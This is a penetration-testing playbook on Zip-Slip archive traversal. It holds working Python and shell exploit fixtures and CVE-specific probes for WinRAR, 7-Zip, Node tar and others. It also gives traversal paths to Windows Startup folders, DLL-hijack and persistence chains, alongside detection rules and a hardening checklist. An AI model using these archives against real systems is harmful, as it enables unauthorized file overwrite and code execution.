# Archive Extraction Path Traversal ("Zip-Slip") — Field Playbook

## Preconditions & Scope

| Item | Requirement |
|---|---|
| Target class | Any service/app that extracts attacker-supplied ZIP, RAR, TAR, TGZ, or 7z |
| Lab | Disposable VM/container with a vulnerable extractor build; host paths must be monitored canaries |
| Baseline | A benign archive with the same member count/naming so you can diff behaviour |
| Tooling | `zip`, `zipinfo`, `7z`, `bsdtar`, Python `zipfile`/`tarfile`, `file`, `stat` |
| Access | Ability to upload/extract an archive to the target; for local-only bugs, direct extractor invocation |

Never run extraction fixtures against a host path you cannot afford to lose. Use a dedicated canary path (`/tmp/archive-slip-outside`) as the "outside" indicator and confirm it stays empty.

---

## Static Triage of a Suspect Archive

**When to use:** Before attempting any extraction-based attack, to decide which primitive the archive uses (name traversal, absolute path, symlink, hardlink, type collision) and whether ordering matters.

1. List members in extraction order, with type and link target. Order is load-bearing — exploits frequently depend on earlier members.
2. Flag: `../`, `..\`, absolute/rooted paths, symlink entries, hardlink entries, device/FIFO entries, duplicate names, same-name type changes, case/Unicode-equivalent collisions.
3. Record every member's link target separately; a member with a safe name can still escape via its target.

```bash
bsdtar -tvf suspect.tar     # ordered TAR members, types, link targets
7z l -slt suspect.7z       # technical metadata, one field per line
zipinfo -v suspect.zip     # ZIP central-directory metadata and offsets
```

4. Do not trust a single ZIP parser. Local-header vs central-directory disagreement is itself a bug class; extract with the target's actual library, not with `zipinfo`.
5. Cross-check against the filesystem semantics that will receive the files (case sensitivity, Unicode normalization, backslash handling, NTFS ADS).

---

## Name-Traversal and Absolute-Path Entries

**When to use:** Baseline Zip-Slip probe against a generic extractor; covers `..` sequences and rooted names.

1. Build the smallest possible probe: one member whose name escapes the destination by exactly one level.
2. Build a second probe with an absolute name to test whether the extractor discards the base directory entirely.
3. Extract into an empty disposable directory and check both the target dir and the outside canary path.

```bash
mkdir -p /tmp/slip/out /tmp/slip/outside
python3 - <<'PY'
import zipfile
with zipfile.ZipFile("slip.zip", "w") as z:
    z.writestr("../outside/PWNED.txt", "ABCD")
with zipfile.ZipFile("abs.zip", "w") as z:
    z.writestr("/tmp/slip/outside/ABS.txt", "ABCD")
PY
unzip slip.zip -d /tmp/slip/out; ls -l /tmp/slip/outside
unzip abs.zip  -d /tmp/slip/out; ls -l /tmp/slip/outside
```

4. Also probe Windows-style separators and rooted Windows paths if the target runs on Windows:

```text
..\..\..\Users\victim\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\payload.exe
C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\payload.exe
```

5. Impact check: if the write lands in Startup/Run/cron/service paths, note the exact target path — that is the persistence primitive, not just an arbitrary overwrite.

---

## .NET `Path.Combine` + `ZipArchiveEntry.FullName`

**When to use:** Source review or dynamic test of .NET code that concatenates a fixed base directory with `entry.FullName`.

**Precondition:** `Path.Combine(base, absoluteName)` returns `absoluteName`, dropping the base entirely. Relative `..\` names traverse from the base.

1. Confirm the code path builds the destination with `Path.Combine` against the entry name and calls `ExtractToFile`/`ExtractToDirectory` without normalisation.
2. Generate a probe that writes to a sibling application directory watched by a scheduled scanner:

```python
import zipfile
with zipfile.ZipFile("slip.zip", "w") as z:
    z.writestr("../app/0xdf.txt", "ABCD")
```

3. Drop the archive into the monitored inbox; success indicator is `C:\samples\app\0xdf.txt` existing while nothing landed in `C:\samples\queue\`.
4. Escalate: an overwritten `.dll`/`.config` in that sibling directory becomes a DLL-hijack chain; the scanner's load is the trigger.
5. Verify the destination is not the extraction identity of a privileged service — arbitrary write as SYSTEM beats arbitrary write as the web user.

---

## User-Controlled Extraction Root

**When to use:** The application derives the extraction directory from a request field (title, project name, slug, SCORM package id) rather than from archive member names.

**Precondition:** A vulnerable pattern needs no traversal inside the archive at all — only in the root-choosing field.

```python
# Vulnerable pattern: the ZIP entries themselves need no ../ components.
extract_root = os.path.join(site_root, "public", "files", user_title)
archive.extractall(extract_root)
```

1. Identify every field that can influence the extraction directory: title, filename, project slug, package name, imported filename.
2. Upload a *valid* archive containing a single canary member (`api.py`) with a benign name — no `../` inside the archive.
3. In each candidate field, place traversal sequences one directory at a time and watch for the canary outside the intended directory:

```text
../../../../app/module
../app
..%2f..%2fapp
```

4. Monitor the intended directory *and* a disposable outside path. A canary appearing outside proves root escape; absence inside the intended directory proves the root moved.
5. If the destination can reach an imported module, overwrite it. Do not conclude the write failed from an HTTP 500 or a connection reset during the worker reload — that is a symptom of a successful overwrite plus reload, not of failure.
6. Root containment check to compare against (component-based, not string-prefix):

```python
base = Path(site_root, "public", "files").resolve()
dest = (base / user_title).resolve()
if not dest.is_relative_to(base):
    raise ValueError("extraction root escapes its base")
```

---

## Link Pivots and Entry Collisions

**When to use:** The target's extractor sanitizes member names but does not re-validate the filesystem state that earlier members created. Treat extraction as an ordered sequence of mutations.

1. **Symlink write-through.** Plant `pivot -> /tmp`, then extract a regular member `pivot/PWNED.txt`. The second name contains no `..`, yet the write escapes if the extractor followed the first member while materialising the second.
2. **Directory-cache / TOCTOU collision.** Emit directory `d/sub/`, replace `d/sub` with a symlink to `/tmp`, then emit `d/sub/PWNED.txt`. Targets extractors that validate or cache the directory once.
3. **Hardlink read/overwrite.** TAR and RAR express hardlinks. A hardlink to an existing host file exposes its contents if a later component serves the extracted name; a colliding regular entry overwrites the linked inode.
   - Limitation: same filesystem only, and subject to OS hardlink permission rules (`fs.protected_hardlinks`, non-root).
4. **Pre-existing / cross-archive pivot.** Reuse a non-empty destination: one archive plants the link, a later extraction writes through it, each passing a stateless header-name check.

```bash
# symlink write-through fixture (Linux)
mkdir -p /tmp/archive-slip-test /tmp/archive-slip-outside
ln -s /tmp/archive-slip-outside /tmp/archive-slip-test/evil
cd /tmp/archive-slip-test
zip -y exploit.zip evil                 # -y preserves symlinks
7z x exploit.zip -o/tmp/archive-slip-target
ls -l /tmp/archive-slip-outside
```

5. Order every fixture as a *sequence*; a directory → symlink → child ordering is the minimum useful corpus.

---

## Filesystem-Equivalence Collisions

**When to use:** The validator resolves two names to different paths than the filesystem does, so a path passes containment yet lands elsewhere.

1. Case: `LINK` vs `link` on case-insensitive filesystems (NTFS, APFS default).
2. Unicode: NFC vs NFD spellings of the same name; compatibility-equivalent `ﬁle` vs `file`.
3. Type change: duplicate member names where one is a directory and a later one is a symlink.
4. Separator mix: `mixed/and\backslash` names — backslash is a separator only on Windows.
5. NTFS alternate data streams: names carrying an ADS suffix (`file.txt:stream`) can redirect the write.
6. Run the corpus only in a disposable VM/container; watch both the destination and the outside canary path after each archive.

| Corpus item | Tests |
|---|---|
| directory → symlink → child | link pivot |
| symlink → colliding regular file | type replacement |
| hardlink → colliding regular file | inode overwrite |
| mixed `/` and `\` | separator normalisation |
| absolute / rooted names | base discarding |
| `.tar.gz` wrappers | double-decompression ordering |

---

## WinRAR ≤ 7.12 (CVE-2025-8088)

**When to use:** Target uses WinRAR for Windows or the Windows `UnRAR` component to unpack user-supplied RAR files.

**Preconditions:** Unpatched WinRAR ≤ 7.12 / UnRAR component. The bypass uses an NTFS alternate data stream in the entry name to escape the selected extraction path.

1. Obtain or build a vulnerable WinRAR 7.12 (or earlier) install in an isolated Windows lab; never on a machine with real user data.
2. Craft the RAR with a purpose-built generator — this flaw's traversal path lives in the ADS name, so the stock `rar` CLI is not sufficient.
3. Plant an entry named like:

```text
..\..\..\Users\victim\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\payload.lnk
```

4. Extract with the output directory set to a disposable path and observe whether the entry lands in the victim's Startup folder instead.
5. Impact chain: LNK in Startup → executed at user logon → persistence + code execution.
6. Real-world lure: spear-phishing attachments abusing this CVE (RomCom / Storm-0978 / UNC2596) to deploy backdoors and enable ransomware. Treat any RAR with an ADS-bearing traversal name as malicious.

---

## 7-Zip ZIP Symlink Traversal → RCE (CVE-2025-11001 / ZDI-25-949)

**When to use:** Target unpacks ZIPs with 7-Zip builds older than 25.00, and a symlink entry is dereferenced during extraction.

**Preconditions:** 7-Zip < 25.00 (fixed in 25.00, July 2025). User interaction is just opening/extracting the archive.

1. Build the symlink fixture on Linux/macOS:

```bash
mkdir -p /tmp/archive-slip-test /tmp/archive-slip-outside
ln -s /tmp/archive-slip-outside /tmp/archive-slip-test/evil
cd /tmp/archive-slip-test
zip -y exploit.zip evil              # -y preserves symlinks
7z x exploit.zip -o/tmp/archive-slip-target
```

2. Success indicator: `/tmp/archive-slip-outside` receives a file, or the extracted `evil` resolves outside the target.
3. Extend to a write-through test: add a regular-file member *beneath* the symlink (`evil/PWNED.txt`) so the escape actually writes a file.
4. Impact path: overwrite `Start Menu/Programs/Startup` or a service-run location → code executes at next logon or service restart.
5. Confirm the target's 7-Zip build; `7z i` reports the version.

---

## Go `mholt/archiver` `Unarchive()` Symlink Collision (CVE-2025-3445)

**When to use:** Target uses `github.com/mholt/archiver` (deprecated) to unpack ZIPs.

**Preconditions:** `mholt/archiver` ≤ 3.5.1. The library extracts a ZIP symlink, then dereferences it when a later regular member has the same name.

1. Generate the collision archive:

```python
import zipfile

with zipfile.ZipFile("exploit.zip", "w") as z:
    link = zipfile.ZipInfo("./x")
    link.create_system = 3
    link.external_attr = 0o120777
    z.writestr(link, "/tmp")
    z.writestr("x", "PWNED")
```

2. Extract with `archiver.Unarchive("exploit.zip", "/tmp/safe")` and check whether `/tmp/PWNED` exists outside `/tmp/safe`.
3. Fix guidance to hand back to the target team: migrate to `mholt/archives` ≥ 0.1.0, or reject link entries and re-resolve every destination immediately before opening it.

---

## CPython `tarfile` Filter Bypass (CVE-2026-11940)

**When to use:** Target uses `tarfile.extractall(filter="data")` or `filter="tar"` — the filters still have had link-order bypasses.

**Preconditions:** Vulnerable CPython release; the bypass requires a hardlink whose target is a symlink archived at a *deeper* path.

1. Build the archive where the hardlink references a symlink stored deeper:
   - deep path: `a/b/c/up` is a symlink to `../..`
   - hardlink member: `exfil` → target `a/b/c/up/../..`
2. Reason about the flaw rather than the literal names: fallback extraction validated the relative symlink at its deep location, then recreated it at the hardlink's shallower location, where the same relative target escapes.
3. Generalised test rule: force validation and materialisation to disagree about the base directory or the final member type.
4. Verification: confirm the extracted tree contains a link whose resolved target is outside the destination.

---

## Node `tar` Hardlink Target Escape (GHSA-83g3-92jg-28cx)

**When to use:** Target uses the Node `tar` package (`tar.extract()`) with default options.

**Preconditions:** `tar` ≤ 7.5.7 affected; 7.5.8 patches it. Default options are sufficient — no special flags needed.

1. Build the ordered fixture where the hardlink's target resolves outside the root through two earlier symlinks:

```text
a/b/c/up -> ../..            (symlink)
a/b/escape -> c/up/../..      (symlink)
exfil => a/b/escape/         (hardlink)
```

2. Extract and inspect: `exfil` appears *visibly inside* the output tree but shares an inode with the chosen outside file.
3. Confirm by inode, not by path:

```bash
stat -c '%i %n' exfil
stat -c '%i %n' /outside/chosen/file
```

4. Consequences: reading `exfil` leaks the outside file's contents; writing `exfil` modifies the original inode.
5. Lesson to encode in your own checks: validating only the final pathname, stripping absolute prefixes, or blocking `..` in the hardlink header is insufficient — resolve link targets after applying all previously extracted filesystem state.

---

## HashiCorp `go-slug` TAR Traversal (CVE-2025-0377)

**When to use:** Target builds slug artifacts with `go-slug` and unpacks them in a later pipeline stage.

**Preconditions:** `go-slug` < v0.16.3 (fixed in v0.16.3). The bug is TAR extraction traversal.

1. Confirm the slug build/unpack path is reachable with a slug whose archive contents you influence.
2. Place a TAR member with `../` traversal and observe whether the unpack step writes outside the slug output directory.
3. Point of impact is usually a downstream consumer that trusts the slug output — check what writes there and with what privileges.

---

## Downstream Read / Arbitrary-File-Read After a "Clean" Extraction

**When to use:** Extraction appears to succeed with no outside file written, but the target later previews, serves, or packages the extracted content.

1. Post-extraction, enumerate leftover links: `find <dest> -type l -exec readlink -f {} \;` and flag any resolved target outside the destination.
2. Hardlinks: compare inode sets of the extracted tree against sensitive host files.
3. Downstream consumers to exercise: previewers, CDNs, file browsers, thumbnailers, package/publish pipelines, antivirus hooks.
4. Reading the extracted link name through any of those consumers yields arbitrary file read with the extractor's privileges.

---

## Endpoint Monitoring

**When to use:** Detection engineering and post-exploitation verification on a target's own endpoints.

1. Alert on new executables, LNK files, scripts, or DLLs written to Startup / Run / cron / systemd unit directories within minutes of an archive being opened by WinRAR, 7-Zip, tar, or unzip.
2. Alert on writes by archive-extractor processes outside their configured output directory.
3. Track archive-opening events (Sysmon Event ID ~7 archive extraction, shell/exec telemetry) and join them to subsequent file-create events in autostart locations.
4. Hunt for ADS-bearing names in recently created archives and in extracted trees.

---

## Hardening Checklist (hand back to the target team)

| Control | Requirement |
|---|---|
| Extractor version | WinRAR 7.13+, 7-Zip 25.00+, Node `tar` 7.5.8+ |
| Path handling | Extract with "Do not extract paths" / "Ignore paths" where available |
| Link policy | Reject symlinks, hardlinks, devices, FIFOs unless explicitly required |
| Destination | Extract into a new empty directory; never merge untrusted members into a tree with attacker-replaceable paths |
| Isolation | Unix: drop privileges + chroot/mount namespace. Windows: AppContainer or sandbox |
| Ordering | Post-extraction scanning is insufficient — the escaped write happens before the scan |
| Custom code | Validate member *and* link target using the target OS's separator/case/Unicode rules; resolve and open without following links; do not separate the containment check from the create/replace operation |
| Consistency | The validator must use the same base and link-emulation semantics as the write path |

---

## Local Reproduction Sandbox

```bash
mkdir -p /tmp/slip/out /tmp/slip/outside
python3 - <<'PY'
import zipfile, os
with zipfile.ZipFile("/tmp/slip/corpus.zip", "w") as z:
    z.writestr("../outside/PWNED.txt", "ABCD")
    link = zipfile.ZipInfo("./x"); link.create_system = 3; link.external_attr = 0o120777
    z.writestr(link, "/tmp/slip/outside")
    z.writestr("x", "PWNED")
PY
7z x /tmp/slip/corpus.zip -o/tmp/slip/out
ls -l /tmp/slip/outside
find /tmp/slip/out -type l -exec readlink -f {} \;
```
